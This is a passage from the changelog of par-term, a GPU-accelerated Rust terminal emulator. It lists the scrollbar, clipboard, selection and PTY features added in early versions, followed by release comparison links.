- Zero compiler warnings
- Clippy clean
- Format verified

---

## [0.1.1] - Scrollbar & Clipboard Features

### Added
- **Visual Scrollbar**: GPU-accelerated scrollbar with custom WGSL shader
  - Auto-hide behavior when no scrollback content available
  - Smooth position tracking and visual feedback
  - Configurable scrollback size (default: 10,000 lines)
- **Scroll Navigation**: Multiple ways to navigate terminal history
  - Mouse wheel scrolling support
  - `PageUp`/`PageDown` for page-by-page navigation
  - `Shift+Home` to jump to top of scrollback
  - `Shift+End` to jump to bottom (current content)
- **Scrollback Rendering**: Properly displays history when scrolled up
  - Shows actual scrollback content instead of current content when scrolled
  - Combines scrollback buffer with current visible content
  - Calculates correct window of lines to display based on scroll position
- **Clipboard Integration**: Full cross-platform clipboard support
  - `Ctrl+V` to paste from clipboard
  - Middle-click paste (configurable via config)
  - Automatic line ending conversion for terminal compatibility
- **Text Selection**: Mouse-based text selection with clipboard integration
  - Click and drag to select text
  - Automatic copy to clipboard on mouse release
  - Support for single-line and multi-line selection
  - Works across scrollback buffer and current content
- **PTY Integration**: Real pseudo-terminal support
  - Automatic shell spawning on startup
  - Cross-platform shell detection (Unix/Windows)
  - PTY resize synchronization with window
  - Real-time terminal output updates at 60fps
- **Shell Exit Handling**: Graceful shutdown on shell exit
  - Exit detection with status message
  - "[Process completed - press any key to exit]" prompt
- **Styled Content Extraction**: Foundation for ANSI color rendering
  - Per-character color and attribute extraction
  - Support for bold, italic, underline attributes
- **Comprehensive Testing**: 23 tests covering core functionality

### Changed
- Improved terminal rendering to use real PTY content
- Enhanced error handling throughout the codebase
- Optimized redraw loop to 60fps

### Fixed
- Code formatting and linting issues
- Test assertions for grid padding behavior
- Module visibility for public API

---

## [0.1.0] - Initial Release

### Added
- Basic terminal window creation
- GPU-accelerated text rendering using wgpu and glyphon
- Cross-platform window management via winit
- Configuration file support (YAML)
- Font size and family configuration
- Window resizing with proper PTY synchronization
- VT sequence support via par-term-emu-core-rust
- Complete keyboard input handling
  - Special keys (arrows, function keys)
  - Modifier keys (Ctrl, Alt, Shift)
  - Control character sequences
- Cross-platform support (macOS, Linux, Windows)

---

## Notes

### Versioning
- **Major version (X.0.0)**: Breaking changes
- **Minor version (0.X.0)**: New features, backward compatible
- **Patch version (0.0.X)**: Bug fixes, minor improvements

### Links
- [GitHub Repository](https://github.com/paulrobello/par-term)
- [Core Library](https://github.com/paulrobello/par-term-emu-core-rust)

### References
- [OSC 8 Hyperlinks Spec](https://gist.github.com/egmontkob/eb114294efbcd5adb1944c9f3cb5feda)
- [Unicode Character Ranges](https://en.wikipedia.org/wiki/Unicode_block)

---

[Unreleased]: https://github.com/paulrobello/par-term/compare/v0.60.1...HEAD
[0.45.2]: https://github.com/paulrobello/par-term/releases/tag/v0.45.2
[0.45.1]: https://github.com/paulrobello/par-term/releases/tag/v0.45.1
[0.45.0]: https://github.com/paulrobello/par-term/releases/tag/v0.45.0
[0.44.0]: https://github.com/paulrobello/par-term/compare/v0.43.0...v0.44.0
[0.43.0]: https://github.com/paulrobello/par-term/compare/v0.42.0...v0.43.0
[0.42.0]: https://github.com/paulrobello/par-term/compare/v0.41.0...v0.42.0
[0.41.0]: https://github.com/paulrobello/par-term/compare/v0.40.0...v0.41.0
[0.40.0]: https://github.com/paulrobello/par-term/compare/v0.39.0...v0.40.0
[0.39.0]: https://github.com/paulrobello/par-term/compare/v0.38.0...v0.39.0
[0.38.0]: https://github.com/paulrobello/par-term/compare/v0.37.1...v0.38.0
[0.37.1]: https://github.com/paulrobello/par-term/compare/v0.37.0...v0.37.1
[0.37.0]: https://github.com/paulrobello/par-term/compare/v0.36.0...v0.37.0
[0.36.0]: https://github.com/paulrobello/par-term/compare/v0.35.2...v0.36.0
[0.35.2]: https://github.com/paulrobello/par-term/compare/v0.35.1...v0.35.2
[0.35.1]: https://github.com/paulrobello/par-term/compare/v0.35.0...v0.35.1
[0.35.0]: https://github.com/paulrobello/par-term/compare/v0.34.0...v0.35.0
[0.34.0]: https://github.com/paulrobello/par-term/compare/v0.33.1...v0.34.0
[0.33.1]: https://github.com/paulrobello/par-term/compare/v0.33.0...v0.33.1
[0.33.0]: https://github.com/paulrobello/par-term/compare/v0.32.3...v0.33.0
[0.32.3]: https://github.com/paulrobello/par-term/compare/v0.32.2...v0.32.3
[0.32.2]: https://github.com/paulrobello/par-term/compare/v0.32.1...v0.32.2
[0.32.1]: https://github.com/paulrobello/par-term/compare/v0.32.0...v0.32.1
[0.32.0]: https://github.com/paulrobello/par-term/compare/v0.31.0...v0.32.0
[0.31.0]: https://github.com/paulrobello/par-term/compare/v0.30.12...v0.31.0
[0.30.12]: https://github.com/paulrobello/par-term/compare/v0.30.11...v0.30.12
[0.30.11]: https://github.com/paulrobello/par-term/compare/v0.30.10...v0.30.11
[0.30.10]: https://github.com/paulrobello/par-term/compare/v0.30.9...v0.30.10
[0.30.9]: https://github.com/paulrobello/par-term/compare/v0.30.8...v0.30.9
[0.30.8]: https://github.com/paulrobello/par-term/compare/v0.30.7...v0.30.8
[0.30.7]: https://github.com/paulrobello/par-term/compare/v0.30.6...v0.30.7
[0.30.6]: https://github.com/paulrobello/par-term/compare/v0.30.5...v0.30.6
[0.30.5]: https://github.com/paulrobello/par-term/compare/v0.30.4...v0.30.5
[0.30.4]: https://github.com/paulrobello/par-term/compare/v0.30.3...v0.30.4
[0.30.3]: https://github.com/paulrobello/par-term/compare/v0.30.2...v0.30.3
[0.30.2]: https://github.com/paulrobello/par-term/compare/v0.30.1...v0.30.2
[0.30.1]: https://github.com/paulrobello/par-term/compare/v0.30.0...v0.30.1
[0.30.0]: https://github.com/paulrobello/par-term/compare/v0.29.2...v0.30.0
[0.29.2]: https://github.com/paulrobello/par-term/compare/v0.29.1...v0.29.2
[0.29.1]: https://github.com/paulrobello/par-term/compare/v0.29.0...v0.29.1
[0.29.0]: https://github.com/paulrobello/par-term/compare/v0.28.0...v0.29.0
[0.28.0]: https://github.com/paulrobello/par-term/compare/v0.27.0...v0.28.0
[0.27.0]: https://github.com/paulrobello/par-term/compare/v0.26.0...v0.27.0
[0.26.0]: https://github.com/paulrobello/par-term/compare/v0.25.0...v0.26.0
[0.25.0]: https://github.com/paulrobello/par-term/compare/v0.24.0...v0.25.0
[0.24.0]: https://github.com/paulrobello/par-term/compare/v0.23.0...v0.24.0
[0.23.0]: https://github.com/paulrobello/par-term/compare/v0.22.0...v0.23.0
[0.22.0]: https://github.com/paulrobello/par-term/compare/v0.21.0...v0.22.0
[0.21.0]: https://github.com/paulrobello/par-term/compare/v0.20.0...v0.21.0
[0.20.0]: https://github.com/paulrobello/par-term/compare/v0.19.0...v0.20.0
[0.19.0]: https://github.com/paulrobello/par-term/compare/v0.18.0...v0.19.0
[0.18.0]: https://github.com/paulrobello/par-term/compare/v0.17.1...v0.18.0
[0.17.1]: https://github.com/paulrobello/par-term/compare/v0.17.0...v0.17.1
[0.17.0]: https://github.com/paulrobello/par-term/compare/v0.16.0...v0.17.0
[0.16.0]: https://github.com/paulrobello/par-term/compare/v0.15.0...v0.16.0
[0.15.0]: https://github.com/paulrobello/par-term/compare/v0.14.0...v0.15.0
[0.14.0]: https://github.com/paulrobello/par-term/compare/v0.13.0...v0.14.0
[0.13.0]: https://github.com/paulrobello/par-term/compare/v0.12.0...v0.13.0
[0.12.0]: https://github.com/paulrobello/par-term/compare/v0.11.0...v0.12.0
[0.11.0]: https://github.com/paulrobello/par-term/compare/v0.10.0...v0.11.0
[0.10.0]: https://github.com/paulrobello/par-term/compare/v0.9.0...v0.10.0
[0.9.0]: https://github.com/paulrobello/par-term/compare/v0.8.0...v0.9.0
[0.8.0]: https://github.com/paulrobello/par-term/compare/v0.7.0...v0.8.0
[0.7.0]: https://github.com/paulrobello/par-term/compare/v0.6.0...v0.7.0
[0.6.0]: https://github.com/paulrobello/par-term/compare/v0.5.0...v0.6.0
[0.5.0]: https://github.com/paulrobello/par-term/compare/v0.4.0...v0.5.0
[0.4.0]: https://github.com/paulrobello/par-term/compare/v0.3.0...v0.4.0
[0.3.0]: https://github.com/paulrobello/par-term/compare/v0.2.0...v0.3.0
[0.2.0]: https://github.com/paulrobello/par-term/compare/v0.1.1...v0.2.0
[0.1.1]: https://github.com/paulrobello/par-term/compare/v0.1.0...v0.1.1
[0.1.0]: https://github.com/paulrobello/par-term/releases/tag/v0.1.0
